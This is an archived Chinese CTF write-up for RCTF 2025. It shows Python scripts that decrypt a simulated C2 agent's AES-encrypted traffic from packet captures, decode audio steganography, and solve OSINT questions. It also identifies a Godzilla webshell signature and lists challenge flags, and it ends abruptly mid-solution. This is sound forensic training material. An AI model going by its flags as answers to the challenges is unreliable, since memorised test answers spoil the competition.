---
title: RCTF 2025 WriteUp
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2025/12/05/rctf-2025-writeup
published_at: '2025-12-05'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: RCTF 2025 Shadows of Asgard Challenge 1 …
license: 版权归原作者所有
content_hash: sha256:5d0d5f82cee2309b48df831e401a47d69c09211e4db3f8a3497d5bdf84b26b41
---

> **原文标题**：RCTF 2025 WriteUp
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2025/12/05/rctf-2025-writeup>
> **发布日期**：2025-12-05 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2025年12月5日2025年12月5日[CTF WriteUp](https://grrchmy.cn/category/ctf-writeup/)

# RCTF 2025

# Shadows of Asgard

## Challenge 1

```bash
Challenge 1: The Merchant's Mask
Loki, master of disguise, never reveals his true intentions at first glance. His C2 server hides behind a false front—a seemingly legitimate corporate website designed to fool mortal eyes.

What is the name of the company Loki used as camouflage on his C2 server's front page?
```

在找到该公司名称：**渊恒科技**

![image-20251118185950219](./images/02.webp)

## Challenge 2

```bash
Challenge 2: The Parasite's Nest
Like a serpent hiding in Yggdrasil's roots, Loki's backdoor didn't run standalone—it parasitized an existing process on Thor's machine to avoid detection.

Identify the complete file path where Loki's C2 agent was running.
```

找到这一条：

![image-20251118193823993](./images/03.webp)

追踪http流，找到密文:

![image-20251118193928250](./images/04.webp)

确定是json文件，直接提取所有的json文件，然后拿密钥去解密，得到明文即可，让AI帮我们完成脚本：

```python
import json
import base64
import re
from scapy.all import rdpcap, Raw
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

def decrypt_payload(json_str):
    try:
        # 清洗数据，有时候提取的数据可能包含HTTP头残余，尝试找到JSON开头和结尾
        if not json_str.strip().startswith(b'{'):
            start = json_str.find(b'{')
            if start != -1:
                json_str = json_str[start:]

        # 尝试解析JSON
        obj = json.loads(json_str)

        if not all(k in obj for k in ["aesKey", "aesIV", "data"]):
            return None

        # 1. 处理 Key: Base64 -> String List -> Bytes
        key_b64 = obj['aesKey']
        key_list_str = base64.b64decode(key_b64).decode('utf-8')
        key = bytes(json.loads(key_list_str))

        # 2. 处理 IV: Base64 -> String List -> Bytes
        iv_b64 = obj['aesIV']
        iv_list_str = base64.b64decode(iv_b64).decode('utf-8')
        iv = bytes(json.loads(iv_list_str))

        # 3. 处理 Data: Base64 -> Hex String -> Bytes
        data_b64 = obj['data']
        data_hex = base64.b64decode(data_b64).decode('utf-8')
        ciphertext = bytes.fromhex(data_hex)

        # 4. 解密
        cipher = AES.new(key, AES.MODE_CBC, iv)
        plaintext = unpad(cipher.decrypt(ciphertext), AES.block_size)

        return plaintext
    except Exception as e:
        # print(f"Debug Error: {e}") # 调试用
        return None

def main():
    pcap_file = 'challenge.pcapng'
    print(f"Reading {pcap_file} using Scapy (this might take a moment)...")

    # 读取 pcap 文件
    packets = rdpcap(pcap_file)

    count = 0
    for pkt in packets:
        # 检查是否包含 Raw 数据 (通常 HTTP Body 在 Raw 层)
        if pkt.haslayer(Raw):
            load = pkt[Raw].load

            # 简单的特征匹配，看是否包含题目中的特征字段
            if b'"agentId"' in load and b'"aesKey"' in load:
                # 尝试提取 JSON 部分
                # 简单的做法是找 { 和 }，但在HTTP流中可能粘包，这里假设每个包里是一个完整的JSON
                try:
                    # 找到 JSON 开始的地方
                    start_idx = load.find(b'{')
                    content = load[start_idx:]

                    decrypted = decrypt_payload(content)
                    if decrypted:
                        count += 1
                        print(f"\n[+] Found and Decrypted Packet #{count}:")
                        try:
                            # 尝试打印为文本
                            print(decrypted.decode('utf-8'))
                        except:
                            # 包含二进制数据则打印 hex
                            print(decrypted)
                            # 如果是文件，可以在这里写出文件
                            # with open(f"output_{count}.bin", "wb") as f:
                            #     f.write(decrypted)
                except Exception as e:
                    continue

    if count == 0:
        print("No valid encrypted JSON packets found.")

if __name__ == "__main__":
    main()
```

运行得到：

```bash
D:\Python\python.exe C:\Users\Tian\Downloads\Shadows_of_Asgard\提取json.py
WARNING: No libpcap provider available ! pcap won't be used
Reading challenge.pcapng using Scapy (this might take a moment)...

[+] Found and Decrypted Packet #1:
{"systemInfo":{"hostname":"DESKTOP-EO5QI9P","username":"dell","osType":"Windows_NT","osRelease":"10.0.17763","platform":"win32","arch":"x64","PID":6796,"Process":"C:\\Users\\dell\\Desktop\\Microsoft VS Code\\Code.exe","IP":["192.168.77.134"],"mode":"egress"},"timestamp":1763017667381}

[+] Found and Decrypted Packet #2:
{"systemInfo":{"hostname":"DESKTOP-EO5QI9P","username":"dell","osType":"Windows_NT","osRelease":"10.0.17763","platform":"win32","arch":"x64","PID":6796,"Process":"C:\\Users\\dell\\Desktop\\Microsoft VS Code\\Code.exe","IP":["192.168.77.134"],"mode":"egress"},"timestamp":1763017668990}

进程已结束，退出代码为 0
```

我们要的就是：

```bash
C:\\Users\\dell\\Desktop\\Microsoft VS Code\\Code.exe
```

## Challenge 3

```bash
Challenge 3: The Hidden Rune
Loki commanded his agent to reveal its current working directory. But the Trickster is never straightforward—his commands are hidden in layers of encryption and steganography.

What is the taskId for the pwd command that Loki executed?
```

用AI给出的脚本:

提示词：

```bash
通信特征：
通信是 HTTP POST，内容是 JSON。
密钥交换：有一个包包含明文 JSON，字段为 aesKey 和 aesIV（通常是十进制数组的 Base64 编码）。
加密数据：其他包的 JSON 中包含 data 字段。这个 data 的值是 Base64 编码，解码后是 Hex 字符串，Hex 解码后才是 AES 加密的二进制流。
要求：
请帮我写一个 Python 脚本，不要使用 pyshark 或 scapy 的协议解析功能（因为可能存在 TCP 分片问题）。
脚本逻辑如下：
以 二进制模式 (rb) 直接读取整个 pcap 文件内容到一个变量中。
使用 正则表达式 (re) 全局搜索包含 aesKey 的 JSON 结构，提取并解析 Key 和 IV。
使用 正则表达式 全局搜索所有疑似 Base64 的字符串片段。
编写一个函数，尝试将这些 Base64 片段解码 -> 转 Hex -> AES-CBC 解密（使用前面提取的 Key/IV）。
如果解密成功且结果包含字符串 "pwd"，则打印完整的解密 JSON 内容。
```

```python
"""
从 challenge.pcapng 中自动：
1. 找到握手 JSON，提取 AES key / IV
2. 扫描所有 base64 片段，筛出 base64(hex(cipher)) 这种
3. 把握手 & 已知输出对应的 base64 标记为“已知”
4. 对剩下“未知”的密文用 AES-256-CBC 解密
5. 打印所有解出的 JSON / 文本，特别是 command == "pwd" 的那条及其 taskId
"""

import re
import json
import base64
from Crypto.Cipher import AES

PCAP_FILE = "challenge.pcapng"

def extract_brace_object(buf: bytes, start: int) -> bytes | None:
    """从某个 '{' 位置开始，用括号匹配把整个 JSON 对象截出来。"""
    depth = 0
    started = False
    for i in range(start, len(buf)):
        b = buf[i]
        if b == ord('{'):
            depth += 1
            started = True
        elif b == ord('}'):
            depth -= 1
            if started and depth == 0:
                return buf[start:i+1]
    return None

def is_hex_ascii(b: bytes) -> bool:
    """判断 bytes 里是否都是十六进制字符（0-9a-fA-F）和空白。"""
    for c in b:
        if c in b"\r\n\t ":
            continue
        if not (ord("0") <= c <= ord("9") or
                ord("a") <= c <= ord("f") or
                ord("A") <= c <= ord("F")):
            return False
    return True

def main():
    data = open(PCAP_FILE, "rb").read()
    print(f"[*] 读入 pcap 大小: {len(data)} bytes")

    # ---------- 1. 找到所有 {"agentId"...} JSON，解析出握手 & 输出 ----------
    json_blobs = []
    for m in re.finditer(re.escape(b'{"agentId"'), data):
        pos = m.start()
        seg = extract_brace_object(data, pos)
        if not seg:
            continue
        seg_clean = seg.replace(b"\r", b"").replace(b"\n", b"")
        try:
            obj = json.loads(seg_clean.decode("latin1"))
        except Exception as e:
            json_blobs.append((pos, None, str(e)))
        else:
            json_blobs.append((pos, obj, None))

    print(f"[*] 找到 {len(json_blobs)} 个以 {{\"agentId\" 开头的 JSON")

    # 握手 JSON：带 aesKey / aesIV 的那几个
    handshakes = [(pos, obj) for pos, obj, err in json_blobs
                  if obj and "aesKey" in obj and "aesIV" in obj]
    if not handshakes:
        raise RuntimeError("没有找到握手 JSON（包含 aesKey/aesIV）")

    pos0, hs0 = handshakes[0]

    # 解析 AES key / IV
    aes_key_arr = json.loads(base64.b64decode(hs0["aesKey"]).decode())
    aes_iv_arr = json.loads(base64.b64decode(hs0["aesIV"]).decode())
    aes_key = bytes(aes_key_arr)
    aes_iv = bytes(aes_iv_arr)

    print(f"[*] AES key len = {len(aes_key)}, iv len = {len(aes_iv)}")

    # 已知输出 JSON（有 outputChannel & data）
    json_outputs = [(pos, obj) for pos, obj, err in json_blobs
                    if obj and "outputChannel" in obj and "data" in obj]
    print(f"[*] 通过 JSON 看到 {len(json_outputs)} 条输出（systemInfo / pwd 等）")

    # ---------- 2. 全局扫 base64(hex) 片段 ----------
    candidates: list[tuple[int, bytes, bytes]] = []
    for m in re.finditer(rb"[A-Za-z0-9+/=]{40,}", data):
        s = m.group(0)
        pos = m.start()
        try:
            dec = base64.b64decode(s, validate=False)
        except Exception:
            continue
        if is_hex_ascii(dec):
            candidates.append((pos, s, dec))

    print(f"[*] 找到疑似 base64(hex(cipher)) 候选 {len(candidates)} 条")

    # ---------- 3. 标记“已知”的握手/输出 base64 ----------
    known_b64 = []
    labels = []

    for idx, (pos, obj) in enumerate(handshakes):
        known_b64.append(obj["data"].encode())
        labels.append(f"handshake{idx}")

    for pos, obj in json_outputs:
        known_b64.append(obj["data"].encode())
        labels.append("output_" + obj["outputChannel"])

    pos_map: dict[int, str] = {}
    for label, s in zip(labels, known_b64):
        start = 0
        while True:
            p = data.find(s, start)
            if p == -1:
                break
            pos_map.setdefault(p, label)
            start = p + 1

    # ---------- 4. 选出“未知候选”，并用 AES 解密 ----------
    def decrypt_hexascii_to_pt(hexascii: bytes) -> bytes | None:
        # 保留 hex 字符
        hex_str = "".join(chr(c) for c in hexascii
                          if chr(c) in "0123456789abcdefABCDEF")
        if len(hex_str) % 2 == 1:
            hex_str = hex_str[:-1]
        enc = bytes.fromhex(hex_str)
        if len(enc) % 16 != 0:
            return None
        cipher = AES.new(aes_key, AES.MODE_CBC, aes_iv)
        pt = cipher.decrypt(enc)
        pad = pt[-1]
        if 1 <= pad <= 16:
            pt = pt[:-pad]
        return pt

    print("\n================ 解密未知候选 ================")
    pwd_tasks = []

    for pos, s, dec in candidates:
        if pos in pos_map:
            # 这条是握手或已知输出，跳过
            continue

        pt = decrypt_hexascii_to_pt(dec)
        print(f"---- pos {pos}, b64len {len(s)}, hexlen {len(dec)}, "
              f"ptlen {None if pt is None else len(pt)}")

        if pt is None:
            continue

        text = pt.decode("utf-8", errors="ignore")
        print(text)
        print()

        # 试着当成 JSON 看是不是命令
        try:
            obj = json.loads(text)
        except Exception:
            continue

        if isinstance(obj, dict) and obj.get("command") == "pwd":
            pwd_tasks.append(obj)

    print("=============== 最终结果 ===============")
    if not pwd_tasks:
        print("没找到 command == 'pwd' 的任务 JSON")
    else:
        for obj in pwd_tasks:
            print(f"command : {obj.get('command')}")
            print(f"taskId  : {obj.get('taskId')}")
            print(f"channel : {obj.get('outputChannel')}")
            print()

if __name__ == "__main__":
    main()
```

## Challenge 4: The Forge of Time

```bash
In Midgard, every realm has its moment of creation. Loki probed Thor's machine to learn when its primary storage was first forged.

When was Thor's C: drive created?
```

提取http数据包，选择json数据类型：

![image-20251119125031089](./images/05.webp)

保存这些json数据，用脚本解密：

我自己再用AI跑脚本，跑不出来，**教训：**
在做 CTF 流量题时，**不要相信数据是规范的**。

- 如果长度是奇数，就砍掉最后一位。
- 如果长度不能整除 BlockSize，就砍掉余数。
- 如果有非白名单字符，就正则替换掉。
- **“宁可解错，不可放过”** 是解密脚本的核心原则

上面是我讨伐我自己的AI的结果

```python
import json
import base64
from Crypto.Cipher import AES

PATH = "new_json.json"

BASE64_CHARS = set(b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=")
HEX_DIGITS = set("0123456789abcdefABCDEF")

def load_lines(path):
    """按二进制读整文件，每一行一个 bytes。"""
    with open(path, "rb") as f:
        return [line.rstrip(b"\r\n") for line in f]

def find_handshake(lines):
    """从可正常解析的 JSON 行里找到带 aesKey / aesIV 的握手行。"""
    for bline in lines:
        try:
            text = bline.decode("latin1")
            obj = json.loads(text)
        except Exception:
            continue

        if "aesKey" in obj and "aesIV" in obj:
            return obj

    raise RuntimeError("在文件中没有找到同时包含 aesKey 和 aesIV 的握手 JSON 行")

def build_aes(handshake):
    """从握手 JSON 里解析出 AES key / IV。"""
    aes_key_str = base64.b64decode(handshake["aesKey"]).decode("utf-8")
    aes_iv_str  = base64.b64decode(handshake["aesIV"]).decode("utf-8")

    aes_key = bytes(json.loads(aes_key_str))   # 32 bytes
    aes_iv  = bytes(json.loads(aes_iv_str))    # 16 bytes

    return aes_key, aes_iv

def extract_data_b64(bline: bytes) -> str | None:
    """
    从一行原始 bytes 里抠出 data 字段对应的 base64 字符串。
    不用 json.loads，直接用字符串匹配 + 过滤。
    """
    key = b'"data":"'
    pos = bline.find(key)
    if pos == -1:
        return None

    # 优先找 ","timestamp": 作为结束
    end = bline.find(b'","timestamp":', pos)
    if end == -1:
        # 退一步，用最后一个 " 当结束
        end = bline.rfind(b'"')
        if end <= pos:
            end = len(bline)

    segment = bline[pos + len(key): end]

    # 只保留 base64 合法字符
    filtered = bytes(ch for ch in segment if ch in BASE64_CHARS)

    # base64 长度必须是 4 的倍数，不是就从末尾砍掉几个补齐
    while filtered and len(filtered) % 4 != 0:
        filtered = filtered[:-1]

    if not filtered:
        return None

    return filtered.decode("ascii")

def decrypt_data(aes_key, aes_iv, data_b64: str) -> str:
    """
    通用解密函数：
    1) base64 解码 → 得到一串“几乎是 hex 串”的 bytes
    2) 从中提取 0-9a-f 字符组成真正 hex 串
    3) hex → 密文 bytes
    4) AES-256-CBC 解密 + PKCS7 去填充
    返回明文字符串（utf-8）
    """
    # base64 → raw bytes
    raw = base64.b64decode(data_b64)

    # Loki 这个实现里 raw 其实是十六进制 ascii，加一点杂质；我们只提取 0-9a-f
    raw_text = raw.decode("latin1")
    hex_str = "".join(ch for ch in raw_text if ch in HEX_DIGITS)

    # 太短就直接把 raw_text 返回（防止误判）
    if len(hex_str) < 32:
        return raw_text

    # hex 长度必须是偶数
    if len(hex_str) % 2 == 1:
        hex_str = hex_str[:-1]

    cipher_bytes = bytes.fromhex(hex_str)

    # AES-CBC 要求长度是 16 的倍数，不是就从末尾砍掉几字节
    trim = len(cipher_bytes) % 16
    if trim:
        cipher_bytes = cipher_bytes[:-trim]

    cipher = AES.new(aes_key, AES.MODE_CBC, aes_iv)
    pt = cipher.decrypt(cipher_bytes)

    # PKCS7 去填充
    pad_len = pt[-1]
    if 0 < pad_len <= 16:
        pt = pt[:-pad_len]

    return pt.decode("utf-8", errors="ignore")

def main():
    lines = load_lines(PATH)

    handshake = find_handshake(lines)
    aes_key, aes_iv = build_aes(handshake)

    print("==================== 解密结果 ====================\n")

    for lineno, bline in enumerate(lines, 1):
        data_b64 = extract_data_b64(bline)
        if not data_b64:
            continue

        try:
            plaintext = decrypt_data(aes_key, aes_iv, data_b64)
        except Exception as e:
            print(f"[!] 第 {lineno} 行 data 解密失败: {e}")
            continue

        print(f"---- 第 {lineno} 行 data 解密内容 ----")
        print(plaintext)
        print()

if __name__ == "__main__":
    main()
```

运行得到：

```bash
Drive: C:
Created: Fri Sep 14 2018 23:09:26 GMT-0700 (Pacific Daylight Time)
Modified: Wed Nov 12 2025 22:52:43 GMT-0800 (Pacific Standard Time)
---
```

## Challenge 5: Raven’s Ominous Gift

```bash
"Two ravens sit upon Odin's shoulders: Huginn (thought) and Muninn (memory). But there is a third raven in Norse tales—one that follows Loki, a harbinger of mischief. They say this raven is inauspicious, a dark omen of trickery to come."

In the final act of his infiltration, Loki left behind a parting gift—a file hidden in plain sight on Thor's compromised machine. This raven's message contains the truth you seek.

What secret message did Loki hide in the file he uploaded?
```

用解密脚本即可：

```python
# -*- coding: utf-8 -*-
"""
从 challenge.pcapng 中自动：
1. 找握手 JSON，提取 AES key / IV
2. 扫描 base64(hex(cipher)) 片段
3. 用 AES-256-CBC 解密这些片段
4. 找到包含 fileData 的上传任务 JSON
5. base64 解码 fileData，打印出 flag
"""

import re
import json
import base64
from Crypto.Cipher import AES

PCAP_FILE = "challenge.pcapng"

def extract_brace_object(buf: bytes, start: int) -> bytes | None:
    """从 start 开始做 {} 括号匹配，截出完整 JSON 对象。"""
    depth = 0
    started = False
    for i in range(start, len(buf)):
        b = buf[i]
        if b == ord("{"):
            depth += 1
            started = True
        elif b == ord("}"):
            depth -= 1
            if started and depth == 0:
                return buf[start:i+1]
    return None

def is_hex_ascii(b: bytes) -> bool:
    """判断 bytes 是否全部为十六进制字符（0-9a-fA-F）和空白。"""
    for c in b:
        if c in b"\r\n\t ":
            continue
        if not (ord("0") <= c <= ord("9") or
                ord("a") <= c <= ord("f") or
                ord("A") <= c <= ord("F")):
            return False
    return True

def decrypt_hexascii(aes_key: bytes, aes_iv: bytes, hexascii: bytes) -> bytes | None:
    """
    将 hex ASCII bytes -> 真正密文字节 -> AES-256-CBC 解密 -> 去 PKCS7 padding，返回明文 bytes。
    """
    # 保留 0-9a-fA-F
    hex_str = "".join(chr(c) for c in hexascii if chr(c) in "0123456789abcdefABCDEF")
    if len(hex_str) < 32:
        return None
    if len(hex_str) % 2 == 1:
        hex_str = hex_str[:-1]

    enc = bytes.fromhex(hex_str)
    if len(enc) % 16 != 0:
        # 必须是整块
        enc = enc[: len(enc) // 16 * 16]
        if not enc:
            return None

    cipher = AES.new(aes_key, AES.MODE_CBC, aes_iv)
    pt = cipher.decrypt(enc)

    pad = pt[-1]
    if 1 <= pad <= 16:
        pt = pt[:-pad]

    return pt

def main():
    data = open(PCAP_FILE, "rb").read()
    print(f"[*] 读取 pcap: {len(data)} bytes")

    # ---------- 1. 找 {"agentId"...} JSON，提取握手 ----------
    json_blobs = []
    for m in re.finditer(re.escape(b'{"agentId"'), data):
        pos = m.start()
        seg = extract_brace_object(data, pos)
        if not seg:
            continue
        seg_clean = seg.replace(b"\r", b"").replace(b"\n", b"")
        try:
            obj = json.loads(seg_clean.decode("latin1"))
        except Exception:
            continue
        json_blobs.append((pos, obj))

    print(f"[*] 找到 {len(json_blobs)} 个以 {{\"agentId\" 开头的 JSON")

    handshakes = [(pos, obj) for pos, obj in json_blobs
                  if "aesKey" in obj and "aesIV" in obj]
    if not handshakes:
        raise RuntimeError("没有找到握手 JSON（包含 aesKey/aesIV）")

    pos_hs, hs = handshakes[0]
    aes_key_arr = json.loads(base64.b64decode(hs["aesKey"]).decode())
    aes_iv_arr  = json.loads(base64.b64decode(hs["aesIV"]).decode())
    aes_key = bytes(aes_key_arr)
    aes_iv  = bytes(aes_iv_arr)

    print(f"[*] AES key len = {len(aes_key)}, iv len = {len(aes_iv)}")

    # ---------- 2. 扫描所有 base64(hex(cipher)) 片段 ----------
    candidates: list[tuple[int, bytes, bytes]] = []
    for m in re.finditer(rb"[A-Za-z0-9+/=]{40,}", data):
        s = m.group(0)
        pos = m.start()
        try:
            dec = base64.b64decode(s, validate=False)
        except Exception:
            continue
        if is_hex_ascii(dec):
            candidates.append((pos, s, dec))

    print(f"[*] 找到疑似 base64(hex(cipher)) 段 {len(candidates)} 条")

    # ---------- 3. 依次解密，寻找包含 fileData 的 JSON ----------
    found_any = False

    for pos, s, hexascii in candidates:
        pt = decrypt_hexascii(aes_key, aes_iv, hexascii)
        if not pt:
            continue

        text = pt.decode("utf-8", errors="ignore").strip()

        # 尝试当 JSON 解析
        try:
            obj = json.loads(text)
        except Exception:
            continue

        # 找上传任务（含 fileData 字段）
        if isinstance(obj, dict) and "fileData" in obj:
            found_any = True
            print("\n================ 找到上传任务 JSON ================")
            print(f"pos: {pos}")
            print(json.dumps(obj, indent=2, ensure_ascii=False))

            b64 = obj["fileData"]
            try:
                file_bytes = base64.b64decode(b64)
                file_text = file_bytes.decode("utf-8", errors="ignore")
            except Exception as e:
                print(f"\n[!] fileData base64 解码失败: {e}")
                continue

            print("\n================ 解出的文件内容 ================")
            print(file_text)
            # 如果里面有 RCTF{...} 就顺手帮你提一遍
            m = re.search(r"RCTF\{.*?\}", file_text)
            if m:
                print("\n================ Flag ==================")
                print(m.group(0))

    if not found_any:
        print("[!] 没有找到包含 fileData 的上传任务 JSON")

if __name__ == "__main__":
    main()
```

得到：

```bash
================ 解出的文件内容 ================
RCTF{they always say Raven is inauspicious}

================ Flag ==================
RCTF{they always say Raven is inauspicious}
```

## 最后flag是：

```bash
RCTF{Wh3n_Th3_R4v3n_S1ngs_4sg4rd_F4lls_S1l3nt}
```

# Wanna Feel Love

## 挑战1

看似垃圾邮寄毫无意义，但是英藏了信息，打开

[spammimic – decoded](https://www.spammimic.com/decode.cgi)

解密得到

```python
Don't just listen to the sound; this file is hiding an 'old relic.' Try looking for the 'comments' that the player isn't supposed to see.
```

## 挑战 2

保存Feel音频，用脚本解密：

```python
import soundfile as sf
import numpy as np

def solve_ask_clustering(filename):
    print(f"正在分析文件: {filename}")
    data, samplerate = sf.read(filename)

    if len(data.shape) > 1:
        data = data[:, 0]  # 取单声道

    # 1. 计算每个 0.05s 切片的能量 (RMS)
    bit_duration = 0.05
    samples_per_bit = int(samplerate * bit_duration)
    total_bits = len(data) // samples_per_bit  # 修正：整除得到块数

    rms_values = []
    for i in range(total_bits):
        start = i * samples_per_bit
        end = start + samples_per_bit
        chunk = data[start:end]
        if len(chunk) > 0:
            rms = np.sqrt(np.mean(chunk ** 2))
            rms_values.append(rms)
        else:
            rms_values.append(0)

    # 2. 寻找动态阈值
    sorted_rms = sorted(rms_values)
    diffs = np.diff(sorted_rms)
    split_index = np.argmax(diffs)
    threshold = (sorted_rms[split_index] + sorted_rms[split_index + 1]) / 2

    # 3. 生成二进制串
    binary_bits = []
    for rms in rms_values:
        if rms > threshold:
            binary_bits.append('1')
        else:
            binary_bits.append('0')
    binary_str = "".join(binary_bits)

    # 4. 检查开头
    if binary_str.startswith("0100100100"):
        print(" 开头匹配成功！正在解码")
    else:
        print(" 开头有差异，请检查输出的阈值是否合理。")
    print("-" * 30)

    # 5. 转 ASCII
    result = ""
    for i in range(0, len(binary_str), 8):
        byte = binary_str[i:i + 8]
        if len(byte) == 8:
            try:
                result += chr(int(byte, 2))
            except:
                result += "?"
    print("解码结果:")
    print(result)
    print("-" * 30)

if __name__ == "__main__":
    solve_ask_clustering('Feel.flac')
```

运行得到：I Feel Fantastic heyheyhey

## 挑战3

谷歌搜索关键词：**“I feel fantastic” urban legend**

就可找到相关文章：[Medium — The story behind “I Feel Fantastic,” Tara The Singing Android, and John Bergeron | by Yitzi Litt | Medium](https://yitzilitt.medium.com/the-story-behind-i-feel-fantastic-tara-the-singing-android-and-john-bergeron-fc83de9e8f36)

[I Feel Fantastic : Creepyblog : Free Download, Borrow, and Streaming : Internet Archive](https://archive.org/details/youtube-rLy-AwdCOmI)

![image-20251119203429326](./images/06.webp)

```python
rLy-AwdCOmI
Creepyblog
2009-04-15
```

## 挑战4

从[“我感到太棒了”、会唱歌的安卓机器人塔拉和约翰·伯格隆背后的故事 | 作者：以兹·利特 | 媒体 — The story behind “I Feel Fantastic,” Tara The Singing Android, and John Bergeron | by Yitzi Litt | Medium](https://yitzilitt.medium.com/the-story-behind-i-feel-fantastic-tara-the-singing-android-and-john-bergeron-fc83de9e8f36)

收集到信息：

```python
https://androidworld.com/prod68.htm
Chris Willis
2004
```

## 挑战5

![image-20251119210707262](./images/07.webp)

直接提交不对，点击链接，链接被自动解析成为：

```bash
https://www.findagrave.com/memorial/63520325/john-louis-bergeron
```

![image-20251119210755588](./images/08.webp)

# Asgard Fallen Down

```bahs
Challenge 1: The First Command
After successfully infiltrating Thor's machine, Loki's agent came to life. Like all beginnings, the first action reveals intent.
Hidden among thousands of scanning requests and server responses, Loki issued his opening move—the first command that set his plan in motion.
Question: What was the first command Loki executed after his agent established connection?
Flag Format: complete_command (The exact command Loki sent to the agent)

Challenge 2: The Heartbeat
Thor's attacks were chaotic—random intervals, sporadic bursts, the rhythm of fury. But Loki's agent operated with cold precision.
Buried in the noise, the agent sent regular heartbeats back to its master, each pulse proving it remained alive and obedient. These signals followed a steady cadence, mechanical and unwavering.
Find the pattern. Find the pulse.
Question: How many seconds passed between each heartbeat of Loki's agent?
Flag Format: integer (e.g., 30)

Challenge 3: The Heart of Iron
"Every warrior has a heart that drives them. For mortals, it beats with blood. For machines, it pulses with silicon and electricity. Loki, ever curious, sought to know the very core of Thor's weapon—the processor that powers his digital fortress."
During his infiltration, Loki commanded his agent to enumerate the environment, cataloging every detail of Thor's system. Among the mundane variables and paths, one piece of information reveals the machine's very identity—its processor, the beating heart of computation.
Like a smith examining the forge that created a sword, Loki identified the specific metal and make of Thor's processor.
Question: What processor model powers Thor's machine?
Flag Format: Complete_Processor_Model_String (e.g., Intel64 Family 6 Model 85 Stepping 4, GenuineIntel

Challenge 4: Odin's Eye
"Odin sacrificed his eye to drink from Mimir's well and gain wisdom. Loki needs no such sacrifice—he simply steals the sight of others."
In the final moments before vanishing, Loki commanded his agent to capture what Thor's own eyes were seeing—a snapshot of the screen, frozen in time. Within this stolen image lies evidence of Thor's own weapons, the very tools he was using to hunt Loki.
The irony is exquisite: Thor's scanner, visible on his own screen, was documented by the very enemy he sought to find.
Question: According to the screenshot Loki exfiltrated, which vulnerability scanning tool was Thor running at that moment?
Flag Format: ToolGithubRepoName (e.g., if the tool's repository is https://github.com/user/AwesomeTool, answer AwesomeTool)
```

## chal1

搜索关键词build(搜索结果有很多，下面是随便找的一个)：

```
  <!-- build:20251115-TUdZeU9HVXdabVl4T0dFd1pXWmxObU5oWVRNellqWm1PV0ZtWkdFM1lqa3hNRGd5TldJNVptWTNZMk16TVRkaFpqUXpZbVExWVRRMlpUUXpOVGN4Tm1ZelkySTNOREUxWmpWak1UZ3dNRGd3Tm1NMU1tUTVaakEzTmpZelpHTmlNREE0T0dJMk9HUTJPVGhpT0RZMk5HSXpNV1kyT0RRMU1UY3dZVGt5TkdNNE1XRmhZakk1TXpka016TTJaRGMyWmpjMk5ETXlZMlk0WlRaa01EVXlZZz09 -->
```

这段字符串是 **Godzilla (哥斯拉)** `WebShell` 工具的经典响应特征，大概率执行的命令就是`whoami`

## chal2

心跳包特征：间隔一定时间，均有通信，且流级上的上下行数据长度固定；

定位(我也不知道怎么定位到207的)：

```bahs
tcp.stream eq 207
```

contact对应之前的`init`(初始化) 是被控端第一次发包初始化，里面有key iv 什么的信息，类似其他协议的握手交换公钥环节。

追踪暗绿色的这一条，请求的是/contact,追踪一下即可得到：

![image-20251204203146518](./images/09.webp)

```bash
 <!-- build:20251115-VdmEJO6SDkVWYkSQD4dPfLnvkmqRUCvrELipO14dfVs= -->
    <!-- version:1.2.3-EjureNfe2IA6jFEZEih84w== -->
    <!-- session:20251115-OTI1ZjcxMTktMDU1Ni00NDEwLTk4MjAtMDFjYTYzOGQ2Zjcz -->
```

得到AES关键数据：

```bash
key:VdmEJO6SDkVWYkSQD4dPfLnvkmqRUCvrELipO14dfVs=
iv:EjureNfe2IA6jFEZEih84w==
```

出现`get /.css`的请求，这是 C2 的一种**隐写/伪装**手段，黑客执行完命令（比如 `systeminfo`）后，把结果加密，伪装成一个 .css 文件或者图片文件发回给服务器。在 `Wireshark`里看到类似 `GET /style.css`但内容全是乱码的，那就是加密后的命令回显。

这是 `C2` 的一种**隐写/伪装**手段。

黑客执行完命令（比如 `systeminfo`）后，把结果加密，伪装成一个`.css`文件或者图片文件发回给服务器。

在 `Wireshark` 里看到类似 `GET /style.css` 但内容全是乱码的，那就是加密后的命令回显

我们往下滑动，`GET /index.html`多次出现，所有这个就是心跳包，第一次是23.621s,第二次是34.81s,大概就是10秒。

所以就是10s

## chal3

提取 http get /styles/theme.css 中的X-data:

直接用脚本提取：

```python
from scapy.all import PcapReader, Raw
import sys

# 这里修改你的文件名
PCAP_FILE = "challenge.pcapng"
TARGET_URI = "/styles/theme.css"

def extract_raw_data():
    print(f"[*] 正在扫描: {PCAP_FILE}")
    print(f"[*] 寻找包含 {TARGET_URI} 的请求...")

    found_count = 0

    try:
        with PcapReader(PCAP_FILE) as pcap:
            for i, pkt in enumerate(pcap):
                # 只处理有负载数据的包
                if pkt.haslayer(Raw):
                    try:
                        # 尝试解码数据包内容
                        payload = pkt[Raw].load.decode('utf-8', errors='ignore')

                        # 检查是否是我们关注的 URL 和 Header
                        if TARGET_URI in payload and "X-Cache-Data:" in payload:
                            found_count += 1
                            print(f"\n[+] 在第 {i + 1} 个数据包找到目标！")

                            # 按行分割，提取特定的 Header
                            lines = payload.split('\r\n')
                            for line in lines:
                                if line.startswith("X-Cache-Data:"):
                                    # 提取冒号后面的内容并去除首尾空格
                                    raw_data = line.split(":", 1)[1].strip()

                                    print("-" * 20 + " 提取内容开始 " + "-" * 20)
                                    print(raw_data)
                                    print("-" * 20 + " 提取内容结束 " + "-" * 20)

                                    # 如果你想把它保存到文件里，取消下面两行的注释
                                    # with open("extracted_data.txt", "w") as f:
                                    #     f.write(raw_data)

                                    break  # 找到这一行就跳出当前包的循环

                    except Exception:
                        continue

        if found_count == 0:
            print("[-] 未找到相关数据包。")
        else:
            print(f"[*] 完成。共找到 {found_count} 条数据。")

    except FileNotFoundError:
        print(f"[!] 找不到文件: {PCAP_FILE}")

if __name__ == "__main__":
    extract_raw_data()
```

得到密文：

```bash
